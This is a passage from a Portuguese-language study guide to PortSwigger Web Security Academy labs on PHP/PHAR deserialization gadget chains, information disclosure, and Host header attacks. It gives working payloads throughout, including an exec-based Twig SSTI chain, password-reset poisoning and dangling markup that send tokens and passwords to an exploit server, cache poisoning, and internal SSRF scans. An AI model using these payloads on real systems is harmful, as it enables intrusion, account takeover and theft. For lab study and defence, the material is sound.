O:14:"CustomTemplate":2:{s:17:"default_desc_type";s:26:"rm /home/carlos/morale.txt";s:4:"desc";O:10:"DefaultMap":1:{s:8:"callback";s:4:"exec";}}
```

**Análise do payload:**
- `CustomTemplate` com `default_desc_type` = o comando a executar
- `desc` = objeto `DefaultMap` com `callback = "exec"`
- Quando `__wakeup()` acessa `desc.default_desc_type`, `DefaultMap.__get()` chama `exec("rm /home/carlos/morale.txt")`

---

### Lab 10 — Using PHAR Deserialization to Deploy a Custom Gadget Chain
**Nível:** Expert  
**Objetivo:** Criar um arquivo PHAR poliglota (JPG+PHAR) com gadget chain que executa SSTI no Twig para deletar o arquivo de carlos, sem usar `unserialize()` explicitamente.

**Contexto:** O site carrega avatares via `avatar.php?avatar=wiener`. O wrapper `phar://` força a desserialização dos metadados do arquivo PHAR. O SSTI do Twig é usado como sink para RCE.

**Passos:**

1. Faça login com `wiener:peter`
2. Acesse `/cgi-bin` — índice de arquivos expõe `Blog.php` e `CustomTemplate.php`
3. Baixe os fontes via extensão `~`:
   - `/cgi-bin/Blog.php~`
   - `/cgi-bin/CustomTemplate.php~`
4. Analise a cadeia de gadgets:
   - `CustomTemplate.$template_file_path` = objeto `Blog`
   - `Blog.$desc` = payload SSTI Twig
   - `file_exists($lockFilePath)` dispara a cadeia
5. Construa o payload SSTI para Twig:
   ```twig
   {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}
   ```
6. Crie script PHP para serializar a gadget chain:
   ```php
   <?php
   class CustomTemplate {}
   class Blog {}
   
   $object = new CustomTemplate;
   $blog = new Blog;
   $blog->desc = '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}';
   $blog->user = 'user';
   $object->template_file_path = $blog;
   
   // Criar PHAR com esses metadados
   $phar = new Phar('exploit.phar');
   $phar->startBuffering();
   $phar->addFromString('test.txt', 'test');
   $phar->setStub("<?php __HALT_COMPILER(); ?>");
   $phar->setMetadata($object);
   $phar->stopBuffering();
   ?>
   ```
7. Execute: `php -d phar.readonly=0 criar_phar.php`
8. Crie um poliglota PHAR/JPG (use script disponível em `portswigger-labs/phar-jpg-polyglot`)
9. Faça upload do arquivo `.jpg` malicioso como avatar
10. No Repeater, modifique a requisição de carregamento do avatar:
    ```
    GET /cgi-bin/avatar.php?avatar=phar://wiener
    ```
11. O wrapper `phar://` desserializa os metadados automaticamente, disparando a gadget chain

**Payload SSTI Twig (no campo `Blog.$desc`):**
```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}
```

---

# PARTE 3 — INFORMATION DISCLOSURE (5 Labs)

## Conceitos Fundamentais

**Information Disclosure** (também chamado de Information Leakage) ocorre quando um site revela involuntariamente informações sensíveis para seus usuários.

### O que Pode ser Exposto

- **Dados de usuários:** credenciais, dados financeiros, PII
- **Dados comerciais:** informações proprietárias, dados de negócios
- **Detalhes técnicos:** software/versões usadas, estrutura de diretórios, mensagens de erro internas

### Causas Comuns

| Causa | Exemplos |
|-------|---------|
| **Conteúdo interno não removido** | Comentários HTML com dados sensíveis, credenciais em código |
| **Configuração insegura** | Debug habilitado em produção, erros verbosos |
| **Design falho** | Respostas distintas para estados de erro (enumeração de usuários) |

### Técnicas de Descoberta

- **Fuzzing:** Inserir dados inesperados em parâmetros e observar respostas
- **Burp Scanner:** Identificação automatizada
- **Engenharia de respostas:** Manipular a aplicação para revelar informações
- **Método TRACE:** Pode revelar headers internos
- **Diretório `.git` exposto:** `wget -r https://site.com/.git/`
- **robots.txt:** Pode revelar caminhos sensíveis
- **Arquivos de backup:** `.bak`, `.php~`, `.old`, `.swp`

### Avaliação de Severidade

Informações técnicas isoladas têm baixo impacto, mas se **habilitam ataques adicionais**, a severidade aumenta significativamente. Foque em exploitabilidade.

---

## Labs de Information Disclosure

---

### Lab 1 — Information Disclosure in Error Messages
**Nível:** Apprentice  
**Objetivo:** Obter o número de versão de um framework vulnerável exposto em mensagens de erro.

**Passos:**

1. Navegue pela aplicação e clique em um produto qualquer
2. Observe que a URL tem um parâmetro `productId` (ex: `?productId=1`)
3. Envie para o Repeater e modifique o `productId` para um valor não-numérico:
   ```
   GET /product?productId=null
   ```
4. A aplicação gera uma exceção e exibe mensagem de erro verbosa:
   ```
   Apache Struts 2 2.3.31
   ```
5. Copie o número da versão e submeta para concluir o lab

**Variações de payload para trigger de erros:**
```
?productId=null
?productId=abc
?productId='
?productId=<script>
```

**Impacto:** A versão do framework pode ser pesquisada por CVEs conhecidos, permitindo ataques direcionados.

---

### Lab 2 — Information Disclosure on Debug Page
**Nível:** Apprentice  
**Objetivo:** Acessar a página de debug `phpinfo.php` e extrair a variável de ambiente `SECRET_KEY`.

**Passos:**

1. Navegue até a página inicial
2. Abra o código-fonte da página (Ctrl+U) ou use o Burp para analisar a resposta
3. Localize um comentário HTML referenciando a página de debug:
   ```html
   <!-- <a href=/cgi-bin/phpinfo.php>Debug</a> -->
   ```
4. Acesse diretamente: `GET /cgi-bin/phpinfo.php`
5. Use Ctrl+F para buscar `SECRET_KEY` na página
6. Copie o valor da variável e submeta

**O que buscar no phpinfo:**
- `SECRET_KEY` — chaves secretas de aplicação
- `DATABASE_PASSWORD` — credenciais de banco
- `AWS_ACCESS_KEY` — credenciais de nuvem
- Caminhos absolutos do sistema de arquivos
- Versões de extensões PHP

---

### Lab 3 — Source Code Disclosure via Backup Files
**Nível:** Apprentice  
**Objetivo:** Descobrir um arquivo de backup com código-fonte contendo a senha do banco de dados PostgreSQL hardcoded.

**Passos:**

1. Acesse o arquivo `robots.txt`:
   ```
   GET /robots.txt
   ```
2. Observe a entrada disallowed:
   ```
   Disallow: /backup
   ```
3. Navegue para `/backup` mesmo sendo bloqueado para bots
4. Veja o índice do diretório — localize `ProductTemplate.java.bak`
5. Baixe o arquivo: `GET /backup/ProductTemplate.java.bak`
6. Busque pela string de conexão com o banco:
   ```java
   // Senha hardcoded no código-fonte:
   String connectionString = "jdbc:postgresql://db:5432/academy?user=postgres&password=SENHA_AQUI";
   ```
7. Submeta a senha para concluir o lab

**Arquivos de backup comuns a verificar:**
```
/backup/
/.bak
/source.zip
/src.tar.gz
index.php.bak
config.php~
database.yml.bak
```

---

### Lab 4 — Authentication Bypass via Information Disclosure
**Nível:** Apprentice  
**Objetivo:** Usar o método HTTP TRACE para descobrir um header customizado de bypass, depois acessar o painel admin e deletar carlos.

**Passos:**

1. Tente acessar `/admin` — mensagem informa que só é acessível por localhost
2. Envie `TRACE /admin` no Repeater:
   ```http
   TRACE /admin HTTP/1.1
   Host: LAB-ID.web-security-academy.net
   ```
3. A resposta TRACE ecoa todos os headers da requisição + headers internos adicionados pelo servidor:
   ```
   X-Custom-IP-Authorization: SEU_IP_REAL
   ```
4. Agora envie `GET /admin` adicionando o header descoberto com valor `127.0.0.1`:
   ```http
   GET /admin HTTP/1.1
   Host: LAB-ID.web-security-academy.net
   X-Custom-IP-Authorization: 127.0.0.1
   ```
5. Acesse o painel admin com sucesso
6. Delete o usuário carlos:
   ```http
   GET /admin/delete?username=carlos HTTP/1.1
   X-Custom-IP-Authorization: 127.0.0.1
   ```

**Por que o TRACE funciona:** O método HTTP TRACE reflete a requisição completa de volta ao cliente, incluindo headers adicionados por proxies e balanceadores de carga internos que normalmente ficam invisíveis.

---

### Lab 5 — Information Disclosure in Version Control History
**Nível:** Apprentice  
**Objetivo:** Explorar um diretório `.git` exposto para extrair a senha do administrador do histórico de commits e deletar carlos.

**Passos:**

1. Verifique se o diretório `.git` está acessível:
   ```
   GET /.git/
   ```
2. Se acessível, baixe o repositório completo recursivamente:
   ```bash
   wget -r https://LAB-ID.web-security-academy.net/.git/
   ```
3. Entre no diretório baixado:
   ```bash
   cd LAB-ID.web-security-academy.net
   ```
4. Analise o histórico de commits:
   ```bash
   git log --oneline
   ```
   Saída exemplo:
   ```
   a1b2c3d Fix admin password
   e4f5g6h Add skeleton admin panel
   ```
5. Veja o que foi alterado no commit suspeito:
   ```bash
   git diff a1b2c3d e4f5g6h
   ```
6. A senha do admin aparece no diff:
   ```
   -ADMIN_PASSWORD="SENHA_AQUI"
   +ADMIN_PASSWORD="[REDACTED]"
   ```
7. Faça login como `administrator` com a senha descoberta
8. Acesse `/admin` e delete carlos

**Comandos git úteis para forense:**
```bash
git log --all --oneline          # Ver todos os commits
git diff HEAD~1                  # Diferença do commit anterior
git show COMMIT_HASH             # Ver conteúdo de um commit específico
git stash list                   # Listar stashes
git grep "password"              # Buscar strings em todo histórico
```

---

# PARTE 4 — HTTP HOST HEADER ATTACKS (6 Labs)

## Conceitos Fundamentais

O header HTTP `Host` é obrigatório desde HTTP/1.1 e identifica qual domínio o cliente quer acessar. É essencial para virtual hosting (vários sites no mesmo IP) e roteamento por proxies reversos.

### Por que Ataques Funcionam

Desenvolvedores frequentemente **confiam implicitamente** no valor do header `Host`, assumindo que não é controlável pelo usuário. Isso leva a:
- Geração de links absolutos usando o valor do `Host`
- Lógica de autorização baseada no `Host`
- Roteamento de requisições para backends baseado no `Host`

### Tipos de Ataques

| Ataque | Mecanismo |
|--------|-----------|
| **Password Reset Poisoning** | Host manipulado aponta o link de reset para domínio do atacante |
| **Web Cache Poisoning** | Host refletido é cacheado e servido a outros usuários |
| **Authentication Bypass** | Host `localhost` ou `127.0.0.1` concede acesso admin |
| **Virtual Host Brute-forcing** | Enumerar subdomínios internos via Host |
| **Routing-based SSRF** | Forçar roteamento interno via Host |
| **SSRF via URL Absoluta** | Usar URL absoluta na request line + Host malicioso |

### Técnicas de Bypass e Teste

```http
# 1. Host arbitrário simples
Host: attacker.com

# 2. Duplicar o header Host
Host: legitimate.com
Host: attacker.com

# 3. Headers de override
X-Forwarded-Host: attacker.com
X-Host: attacker.com
X-Forwarded-Server: attacker.com
X-Original-Host: attacker.com

# 4. URL absoluta na request line
GET https://legitimate.com/ HTTP/1.1
Host: attacker.com

# 5. Dangling markup via porta
Host: legitimate.com:'<a href="//attacker.com/?

# 6. Contornar validação com subdomain
Host: legitimate.com.attacker.com

# 7. Whitespace injection
Host: legitimate.com attacker.com
```

---

## Labs de HTTP Host Header Attacks

---

### Lab 1 — Basic Password Reset Poisoning
**Nível:** Apprentice  
**Objetivo:** Manipular o header Host para capturar o token de reset de senha de carlos via exploit server.

**Passos:**

1. Inicie um reset de senha para sua própria conta (`wiener`)
2. Verifique o email recebido — note que o link de reset usa o domínio do header `Host`
3. No Burp, capture a requisição `POST /forgot-password`:
   ```http
   POST /forgot-password HTTP/1.1
   Host: LAB-ID.web-security-academy.net
   
   username=wiener
   ```
4. Envie para o Repeater e altere dois campos:
   - `Host:` → `EXPLOIT-SERVER-ID.exploit-server.net`
   - `username=wiener` → `username=carlos`
5. Envie a requisição
6. Acesse o access log do exploit server — localize a requisição GET com o token de carlos
7. Extraia o token da URL do access log
8. Use o token para acessar o reset de senha de carlos:
   ```
   GET /forgot-password?temp-forgot-password-token=TOKEN_CAPTURADO
   ```
9. Defina uma nova senha para carlos e faça login

**Payload:**
```http
POST /forgot-password HTTP/1.1
Host: EXPLOIT-SERVER-ID.exploit-server.net

username=carlos
```

**Por que funciona:** O servidor gera o link de reset usando o valor do header `Host`, resultando em:
```
https://EXPLOIT-SERVER-ID.exploit-server.net/forgot-password?temp-forgot-password-token=TOKEN
```
Carlos clica no link, o token aparece no access log do exploit server.

---

### Lab 2 — Password Reset Poisoning via Dangling Markup
**Nível:** Expert  
**Objetivo:** Usar dangling markup para capturar a senha temporária de carlos via email scanner que processa o email automaticamente.

**Contexto:** O reset não envia um token mas uma senha temporária diretamente no corpo do email. O email é processado pelo scanner "MacCarthy Email Security" que segue links. Usar dangling markup faz o scanner vazar a senha.

**Passos:**

1. Inicie um reset para `wiener` e observe o email — contém senha temporária (não token)
2. Observe que o link no email aponta para a página de login (não contém a senha)
3. Teste o payload de dangling markup no header Host — appende um `<a href` não fechado:
   ```
   Host: LAB-ID.web-security-academy.net:'<a href="//EXPLOIT-SERVER-ID.exploit-server.net/?
   ```
4. O email gerado terá markup não fechado que o scanner de email "conserta" seguindo o link
5. A parte seguinte do email (incluindo a senha) é incluída como parâmetro GET na URL do atacante
6. No access log do exploit server, procure:
   ```
   GET /?/login'>SENHA_TEMPORARIA_DE_CARLOS
   ```
7. Repita o ataque substituindo `username=carlos`

**Payload (header Host):**
```
Host: LAB-ID.web-security-academy.net:'<a href="//EXPLOIT-SERVER-ID.exploit-server.net/?
```

**Email resultante (simplificado):**
```
Click here to login: <a href='https://LAB-ID...net:'<a href="//EXPLOIT-SERVER.net/?/login'>SENHA_TEMP</a>
```

O scanner de email segue o href malicioso, enviando a senha como parâmetro GET para o exploit server.

---

### Lab 3 — Web Cache Poisoning via Ambiguous Requests
**Nível:** Practitioner  
**Objetivo:** Envenenas o cache adicionando um segundo header Host cujo valor é refletido na URL de importação de script, enquanto o primeiro Host é usado para validação.

**Contexto:** O servidor valida o primeiro header `Host` mas reflete o segundo na URL do script JavaScript. O cache ignora o segundo header.

**Passos:**

1. Envie `GET /` para o Repeater
2. Confirme que modificar o Host único bloqueia o acesso
3. Adicione um **segundo header Host** (com valor diferente):
   ```http
   GET / HTTP/1.1
   Host: LAB-ID.web-security-academy.net
   Host: EXPLOIT-SERVER-ID.exploit-server.net
   ```
4. Observe que o segundo Host é refletido na URL de `/resources/js/tracking.js`
5. Configure o exploit server com `/resources/js/tracking.js` contendo `alert(document.cookie)`
6. Adicione cache-buster inicialmente para confirmar o comportamento
7. Reenvie sem cache-buster até `X-Cache: hit`
8. Vítima acessa a página e o script malicioso é carregado do exploit server

**Payload:**
```http
GET / HTTP/1.1
Host: LAB-ID.web-security-academy.net
Host: EXPLOIT-SERVER-ID.exploit-server.net

```

---

### Lab 4 — Host Header Authentication Bypass
**Nível:** Apprentice  
**Objetivo:** Explorar lógica de autorização baseada no Host header para acessar o painel admin restrito a localhost.

**Passos:**

1. Tente acessar `GET /admin` — resposta informa que o painel é apenas para usuários locais
2. Verifique `GET /robots.txt` — confirma existência de `/admin`
3. No Repeater, modifique o Host header:
   ```http
   GET /admin HTTP/1.1
   Host: localhost
   ```
4. Acesso concedido ao painel administrativo
5. Delete o usuário carlos:
   ```http
   GET /admin/delete?username=carlos HTTP/1.1
   Host: localhost
   ```

**Payload:**
```http
GET /admin HTTP/1.1
Host: localhost

```

**Variações para tentar se `localhost` não funcionar:**
```
Host: 127.0.0.1
Host: 0.0.0.0
Host: 0
Host: ::1
Host: admin.internal
Host: internal
```

---

### Lab 5 — Routing-based SSRF
**Nível:** Practitioner  
**Objetivo:** Explorar o roteamento baseado no Host header para forçar o servidor a acessar o painel admin interno na faixa `192.168.0.0/24` e deletar carlos.

**Passos:**

1. Envie `GET /` para o Repeater
2. Substitua o Host por Burp Collaborator:
   ```http
   GET / HTTP/1.1
   Host: SEU-COLLABORATOR-ID.burpcollaborator.net
   ```
3. Verifique interações no Burp Collaborator — confirme que o servidor emite requisições DNS/HTTP para o domínio especificado
4. Isso confirma roteamento baseado no Host sem validação
5. Envie para o Intruder e configure varredura da faixa interna:
   - Desmarque "Update Host header to match target"
   - Configure: `Host: 192.168.0.§1§`
   - Payload: Numbers, 0-255, step 1
6. Inicie o ataque — identifique IP que retorna `302` para `/admin`
7. No Repeater, acesse com o IP descoberto:
   ```http
   GET /admin HTTP/1.1
   Host: 192.168.0.X
   ```
8. Identifique o token CSRF no formulário de admin
9. Delete carlos:
   ```http
   POST /admin/delete HTTP/1.1
   Host: 192.168.0.X
   Cookie: session=COOKIE_DE_SESSAO
   
   csrf=TOKEN_CSRF&username=carlos
   ```

**Payload de varredura (Intruder):**
```http
GET / HTTP/1.1
Host: 192.168.0.§0§

```

---

### Lab 6 — SSRF via Flawed Request Parsing
**Nível:** Expert  
**Objetivo:** Explorar uma falha de parsing onde o servidor valida a URL absoluta mas não o Host header, permitindo SSRF para acessar o admin interno.

**Contexto:** O servidor bloqueia Host headers modificados em requisições normais. Porém, quando uma URL absoluta é fornecida na request line, o servidor valida o host da URL em vez do header `Host`.

**Passos:**

1. Tente modificar o Host header normalmente — é bloqueado
2. Substitua a request line para incluir URL absoluta:
   ```http
   GET https://LAB-ID.web-security-academy.net/ HTTP/1.1
   Host: attacker.com
   ```
3. Observe que agora funciona — o servidor usa a URL para routing mas o Host está livre
4. Use Burp Collaborator no Host para confirmar SSRF:
   ```http
   GET https://LAB-ID.web-security-academy.net/ HTTP/1.1
   Host: SEU-COLLABORATOR.burpcollaborator.net
   ```
5. Confirme interações no Collaborator
6. Varra a faixa interna via Intruder com URL absoluta + Host interno:
   ```http
   GET https://LAB-ID.web-security-academy.net/ HTTP/1.1
   Host: 192.168.0.§0§
   ```
7. Identifique IP do painel admin (resposta 302)
8. Acesse `/admin` com URL absoluta + Host interno:
   ```http
   GET https://LAB-ID.web-security-academy.net/admin HTTP/1.1
   Host: 192.168.0.X
   ```
9. Extraia CSRF token e delete carlos:
   ```http
   POST https://LAB-ID.web-security-academy.net/admin/delete HTTP/1.1
   Host: 192.168.0.X
   
   csrf=TOKEN&username=carlos
   ```

**Payload principal:**
```http
GET https://LAB-ID.web-security-academy.net/ HTTP/1.1
Host: 192.168.0.§0§

```

---

# APÊNDICE — Referência Rápida

## Checklist: Web Cache Poisoning

```
[ ] Executar Param Miner para descobrir unkeyed headers
[ ] Testar X-Forwarded-Host, X-Forwarded-Scheme, X-Host
[ ] Usar cache-buster para testes iniciais
[ ] Verificar X-Cache: hit/miss nas respostas
[ ] Confirmar reflexão do header na resposta
[ ] Configurar arquivo no exploit server
[ ] Remover cache-buster e reenenviar até hit
[ ] Verificar que a vítima recebe a resposta envenenada
```

## Checklist: Insecure Deserialization

```
[ ] Identificar cookies/tokens com rO0AB (Java) ou O: (PHP)
[ ] Decodificar Base64 e analisar o objeto
[ ] PHP: tentar modificar atributos booleanos/inteiros
[ ] PHP: buscar arquivos de backup .php~
[ ] Java: identificar classpath (erro revela versão do framework)
[ ] Usar ysoserial para gadget chains Java conhecidas
[ ] Usar PHPGGC para gadget chains PHP conhecidas
[ ] PHAR: verificar se há upload de arquivo + wrapper phar://
```

## Checklist: Information Disclosure

```
[ ] Verificar robots.txt
[ ] Analisar código-fonte HTML (comentários)
[ ] Testar TRACE em endpoints sensíveis
[ ] Verificar /.git/ recursivamente
[ ] Buscar arquivos de backup (.bak, .php~, .old, .swp)
[ ] Testar parâmetros com valores inválidos (trigger de erros)
[ ] Acessar /cgi-bin/phpinfo.php e variações
[ ] Usar Burp Scanner para detecção automatizada
```

## Checklist: HTTP Host Header

```
[ ] Verificar se Host arbitrário é aceito sem erro
[ ] Testar X-Forwarded-Host como alternativa
[ ] Tentar Host: localhost para bypass de admin
[ ] Verificar password reset — o link inclui o Host?
[ ] Testar dois headers Host para cache poisoning
[ ] Usar Burp Collaborator para confirmar SSRF via Host
[ ] Varrer 192.168.0.0/24 e 10.0.0.0/8 via Intruder
[ ] Testar URL absoluta + Host manipulado
[ ] Tentar dangling markup via porta: host.com:'<a href="//attacker.com/?
```

## Headers Unkeyed mais Comuns

```
X-Forwarded-Host
X-Forwarded-Scheme
X-Forwarded-For
X-Original-URL
X-Rewrite-URL
X-Host
X-Forwarded-Server
X-HTTP-Host-Override
Forwarded
```

## Gadget Chains ysoserial Comuns

```bash
URLDNS          # Detecção universal (DNS lookup)
CommonsCollections1  # Apache Commons Collections
CommonsCollections2  # Apache Commons Collections
CommonsCollections4  # Apache Commons Collections (Java 8+)
CommonsCollections6  # Bypass de módulo
Spring1         # Spring Framework
Hibernate1      # Hibernate ORM
Groovy1         # Groovy
```

## Gadget Chains PHPGGC Comuns

```bash
# Symfony
Symfony/RCE1 through Symfony/RCE7

# Laravel
Laravel/RCE1 through Laravel/RCE9

# Guzzle
Guzzle/FW1    # File write

# Yii
Yii/RCE1

# Magento
Magento/FW1   # File write
```

---

*Documento elaborado para fins educacionais e de pesquisa em segurança — PortSwigger Web Security Academy*  
*Referências: portswigger.net/web-security — Todos os labs são realizados em ambientes legalmente provisionados*
